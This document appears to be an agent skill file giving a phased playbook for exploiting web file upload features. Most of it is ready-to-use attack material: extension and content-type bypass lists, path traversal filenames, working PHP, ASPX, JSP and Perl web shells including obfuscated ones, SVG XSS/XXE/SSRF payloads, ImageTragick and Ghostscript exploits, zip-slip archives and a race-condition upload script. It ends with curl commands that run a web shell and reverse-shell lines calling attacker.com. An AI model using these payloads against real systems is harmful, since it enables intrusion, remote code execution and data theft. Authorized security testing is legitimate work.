---
name: file-upload
description: "Comprehensive file upload vulnerability testing: extension bypass, content-type bypass, magic bytes bypass, path traversal, polyglot files, web shells, and upload-to-RCE chains across all major platforms."
---

# File Upload Security Testing

Deep file upload vulnerability testing based on real-world research, CVE analysis, and bug bounty findings.

## References

- OWASP File Upload Cheat Sheet
- PayloadsAllTheThings - Upload
- Bug bounty upload bypass writeups

---

## PHASE 1: Reconnaissance

### 1.1 Identify Upload Points

- [ ] Profile picture/avatar upload
- [ ] Document upload (PDF, DOC, XLS)
- [ ] Image upload (galleries, posts)
- [ ] File attachment (messages, tickets)
- [ ] Import/export features
- [ ] Resume/CV upload
- [ ] Plugin/theme upload (CMS)
- [ ] Backup restore
- [ ] Media library

### 1.2 Analyze Upload Behavior

```bash
# What file types are accepted?
# What is the max file size?
# Where are files stored?
# Are filenames preserved?
# Can we access uploaded files directly?
# What server-side processing happens?
```

---

## PHASE 2: Extension Bypass

### 2.1 Basic Extension Bypass

```bash
# PHP
shell.php
shell.pHp
shell.PHP
shell.php3
shell.php4
shell.php5
shell.php7
shell.phtml
shell.phar
shell.phps
shell.pht
shell.pgif
shell.shtml
shell.htaccess
shell.phar.jpg

# ASP/ASPX
shell.asp
shell.aspx
shell.ashx
shell.asmx
shell.asa
shell.cer
shell.cdx
shell.config

# JSP
shell.jsp
shell.jspx
shell.jsw
shell.jsv
shell.jspf

# Perl/CGI
shell.pl
shell.pm
shell.cgi

# Python
shell.py

# Ruby
shell.rb
```

### 2.2 Double Extension

```bash
shell.php.jpg
shell.php.png
shell.php.gif
shell.php.txt
shell.php.pdf
shell.jpg.php
shell.png.php
```

### 2.3 Null Byte Injection

```bash
# Works on older systems
shell.php%00.jpg
shell.php%00.png
shell.php%00.gif
shell.php\x00.jpg
shell.php.jpg (then path traversal to .php)
```

### 2.4 Case Manipulation

```bash
shell.pHp
shell.PhP
shell.PHP
shell.pHP
shell.phP
shell.PHp
```

### 2.5 Special Characters

```bash
shell.php.
shell.php..
shell.php...
shell.php;.jpg
shell.php%20
shell.php%0a
shell.php%0d%0a
shell.php%00
shell.php/
shell.php\
```

### 2.6 Unicode/Encoding

```bash
shell.p%68p
shell.%70%68%70
shell.php%c0%80
shell.php%ef%bc%8e
shell.php::$DATA   # Windows NTFS
```

---

## PHASE 3: Content-Type Bypass

### 3.1 Modify Content-Type Header

```http
# Original (blocked)
Content-Type: application/x-php

# Bypass attempts
Content-Type: image/jpeg
Content-Type: image/png
Content-Type: image/gif
Content-Type: image/svg+xml
Content-Type: application/octet-stream
Content-Type: text/plain
Content-Type: application/pdf

# Combined with extension bypass
Filename: shell.php
Content-Type: image/jpeg
```

### 3.2 Content-Type + Extension

```http
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
```

---

## PHASE 4: Magic Bytes Bypass

### 4.1 File Signatures

| File Type | Magic Bytes (Hex) | ASCII |
|-----------|-------------------|-------|
| JPEG | `FF D8 FF` | ÿØÿ |
| PNG | `89 50 4E 47 0D 0A 1A 0A` | .PNG.... |
| GIF | `47 49 46 38` | GIF8 |
| PDF | `25 50 44 46` | %PDF |
| ZIP | `50 4B 03 04` | PK.. |
| RAR | `52 61 72 21` | Rar! |
| BMP | `42 4D` | BM |
| WEBP | `52 49 46 46` | RIFF |
| MP4 | `00 00 00 20 66 74 79 70` | ....ftyp |

### 4.2 Prepend Magic Bytes

```bash
# GIF + PHP
GIF89a<?php system($_GET['cmd']); ?>

# PNG + PHP
echo -n -e '\x89PNG\r\n\x1a\n<?php system($_GET["cmd"]); ?>' > shell.png.php

# JPEG + PHP (using exiftool)
exiftool -Comment='<?php system($_GET["cmd"]); ?>' shell.jpg
mv shell.jpg shell.php.jpg
```

### 4.3 Polyglot Files

```bash
# GIFAR (GIF + JAR)
# Valid as both GIF and JAR

# PNG + PHP
# Valid PNG header with PHP code in metadata

# PDF + JavaScript
# Valid PDF with embedded JavaScript
```

---

## PHASE 5: Path Traversal in Filename

### 5.1 Basic Traversal

```bash
../../../var/www/html/shell.php
..%2f..%2f..%2fvar/www/html/shell.php
....//....//....//var/www/html/shell.php
..%252f..%252f..%252fvar/www/html/shell.php
%2e%2e%2f%2e%2e%2f%2e%2e%2fvar/www/html/shell.php
..\/..\/..\/var/www/html/shell.php
```

### 5.2 Windows Traversal

```bash
..\..\..\inetpub\wwwroot\shell.aspx
..%5c..%5c..%5cinetpub\wwwroot\shell.aspx
....\\....\\....\\inetpub\wwwroot\shell.aspx
```

### 5.3 Absolute Path

```bash
/var/www/html/shell.php
/etc/passwd
C:\inetpub\wwwroot\shell.aspx
```

---

## PHASE 6: Web Shells

### 6.1 PHP Shells

```php
// Minimal PHP shell
<?php system($_GET['cmd']); ?>

// Alternative functions
<?php exec($_GET['cmd']); ?>
<?php shell_exec($_GET['cmd']); ?>
<?php passthru($_GET['cmd']); ?>
<?php `$_GET['cmd']`; ?>
<?php popen($_GET['cmd'], 'r'); ?>
<?php proc_open($_GET['cmd'], $desc, $pipes); ?>
<?php pcntl_exec('/bin/sh', ['-c', $_GET['cmd']]); ?>

// Obfuscated
<?=$_GET[0]($_GET[1]);?>
<?php $_GET['a']($_GET['b']); ?>
<?php eval($_POST['c']); ?>
<?php assert($_REQUEST['c']); ?>
<?php preg_replace('/.*/e', $_POST['c'], ''); ?>  // PHP < 7.0
<?php create_function('', $_POST['c'])(); ?>      // PHP < 7.2

// Encoded
<?php eval(base64_decode('c3lzdGVtKCRfR0VUWydjbWQnXSk7')); ?>
```

### 6.2 ASP/ASPX Shells

```asp
# ASP Classic
<%eval request("cmd")%>
<%execute request("cmd")%>

# ASPX
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
Process p = new Process();
p.StartInfo.FileName = "cmd.exe";
p.StartInfo.Arguments = "/c " + Request["cmd"];
p.StartInfo.RedirectStandardOutput = true;
p.StartInfo.UseShellExecute = false;
p.Start();
Response.Write(p.StandardOutput.ReadToEnd());
%>
```

### 6.3 JSP Shell

```jsp
<%@ page import="java.util.*,java.io.*"%>
<%
String cmd = request.getParameter("cmd");
Process p = Runtime.getRuntime().exec(cmd);
OutputStream os = p.getOutputStream();
InputStream in = p.getInputStream();
DataInputStream dis = new DataInputStream(in);
String dirone = dis.readLine();
while ( dirone != null ) {
  out.println(dirone);
  dirone = dis.readLine();
}
%>
```

### 6.4 Python Shell

```python
import os
os.system(input())
```

### 6.5 Perl Shell

```perl
#!/usr/bin/perl
use CGI qw(:standard);
print header;
print `$ENV{QUERY_STRING}`;
```

---

## PHASE 7: SVG/XML Attacks

### 7.1 XSS via SVG

```xml
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <script type="text/javascript">alert(document.domain);</script>
</svg>

<!-- Alternative -->
<svg onload="alert(1)">
<svg><script>alert(1)</script></svg>

<!-- Using foreignObject -->
<svg>
  <foreignObject>
    <body xmlns="http://www.w3.org/1999/xhtml" onload="alert(1)">
    </body>
  </foreignObject>
</svg>
```

### 7.2 XXE via SVG

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

### 7.3 SSRF via SVG

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://internal-server/admin"/>
</svg>
```

---

## PHASE 8: Image Processing Attacks

### 8.1 ImageMagick (ImageTragick)

```
# CVE-2016-3714 - Shell command injection
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|id")'
pop graphic-context

# Save as exploit.mvg or exploit.svg
```

### 8.2 Ghostscript

```postscript
%!PS
userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%id) currentdevice putdeviceprops
```

### 8.3 PIL/Pillow

```python
# CVE-2022-22817 - Arbitrary code execution
# Specially crafted image exploiting eval() in PIL.ImageMath
```

---

## PHASE 9: Archive Attacks

### 9.1 Zip Slip

```bash
# Create malicious zip with path traversal
zip payload.zip ../../../var/www/html/shell.php

# Using evilarc
python evilarc.py -f shell.php -o unix -p var/www/html -d 3 payload.zip
```

### 9.2 Zip Bomb

```bash
# Small file that expands to huge size
# Can cause DoS during extraction
```

### 9.3 Symlink Attack

```bash
# Zip containing symlink
ln -s /etc/passwd link
zip --symlinks payload.zip link
```

---

## PHASE 10: Advanced Techniques

### 10.1 Race Condition

```python
# Upload file, access before deletion
import threading
import requests

def upload():
    while True:
        requests.post(url, files={'file': ('shell.php', '<?php system($_GET["cmd"]); ?>')})

def access():
    while True:
        r = requests.get(f'{url}/uploads/shell.php?cmd=id')
        if '200' in str(r.status_code):
            print(r.text)

# Start threads
threading.Thread(target=upload).start()
threading.Thread(target=access).start()
```

### 10.2 Server-Side Include (SSI)

```html
<!--#exec cmd="id" -->
<!--#include virtual="/etc/passwd" -->
<!--#echo var="DOCUMENT_ROOT" -->
```

### 10.3 .htaccess Upload

```apache
# Allow PHP execution in directory
AddType application/x-httpd-php .txt

# Or
<FilesMatch "\.jpg$">
  SetHandler application/x-httpd-php
</FilesMatch>
```

### 10.4 web.config Upload (IIS)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers>
      <add name="PHP" path="*.jpg" verb="*" modules="IsapiModule"
           scriptProcessor="C:\PHP\php-cgi.exe" resourceType="Unspecified"/>
    </handlers>
  </system.webServer>
</configuration>
```

---

## PHASE 11: Post-Upload Exploitation

### 11.1 Find Uploaded Files

```bash
# Common paths
/uploads/
/upload/
/files/
/images/
/media/
/attachments/
/documents/
/assets/
/static/
/public/
/user_uploads/
/wp-content/uploads/
```

### 11.2 Execute Web Shell

```bash
curl "https://target.com/uploads/shell.php?cmd=id"
curl "https://target.com/uploads/shell.php?cmd=whoami"
curl "https://target.com/uploads/shell.php?cmd=cat%20/etc/passwd"
```

### 11.3 Upgrade to Reverse Shell

```bash
# In web shell
cmd=nc%20-e%20/bin/sh%20attacker.com%204444
cmd=bash%20-i%20>%26%20/dev/tcp/attacker.com/4444%200>%261
cmd=php%20-r%20%27shell_exec("bash -i >& /dev/tcp/attacker.com/4444 0>&1");%27
```

---

## Tools

| Tool | Purpose |
|------|---------|
| fuxploider | Automated file upload fuzzing |
| upload_scanner | Burp extension for upload testing |
| wfuzz | Fuzzing upload parameters |
| exiftool | Inject code in image metadata |
| evilarc | Create path traversal archives |

---

## Completion Checklist

- [ ] All upload points identified
- [ ] Extension bypass tested (all variations)
- [ ] Content-Type bypass tested
- [ ] Magic bytes bypass tested
- [ ] Path traversal in filename tested
- [ ] SVG/XML attacks tested
- [ ] Archive attacks tested
- [ ] Server-specific bypasses tested
- [ ] Working web shell achieved
- [ ] All findings documented with PoC
